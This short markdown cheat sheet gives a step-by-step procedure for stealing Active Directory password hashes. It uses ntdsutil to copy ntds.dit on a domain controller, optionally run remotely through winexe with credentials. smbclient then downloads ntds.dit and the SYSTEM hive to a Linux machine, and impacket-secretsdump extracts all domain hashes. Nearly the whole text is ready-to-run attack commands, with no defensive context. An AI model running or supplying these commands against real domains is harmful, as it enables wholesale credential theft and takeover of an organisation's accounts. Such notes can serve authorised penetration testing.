# Get domain hashes
## Generate ntds.dit file
From a privileged cmd.exe on the Domain Controller, run:  
```
ntdsutil "ac i ntds" "ifm" "create full c:\temp\robb" q q
```
Or you can directly run this from your linux (`winexe` is not preinstalled on every Linux distribution):
```
winexe -U <USER>%<PASSWORD> //<DC_IP> 'cmd.exe /c ntdsutil "ac i ntds" "ifm" "create full c:\temp\robb" q q'
```

## Donwload it on your linux box
Then, donwload these two files on your Linux machine:
```
smbclient -U <USERNAME>%<PASSWORD> \\\\<DC_IP>\\C$ -c 'get "temp\robb\Active Directory\ntds.dit" ntds.dit'
smbclient -U <USERNAME>%<PASSWORD> \\\\<DC_IP>\\C$ -c 'get temp\robb\registry\SYSTEM SYSTEM'
```
## Extract the hashes
Extract the hashes with impacket:
```
impacket-secretsdump -system <PATH_TO_SYSTEM_FILE> -ntds <PATH_TO_ntds.dit_FILE> LOCAL > hashes.txt
```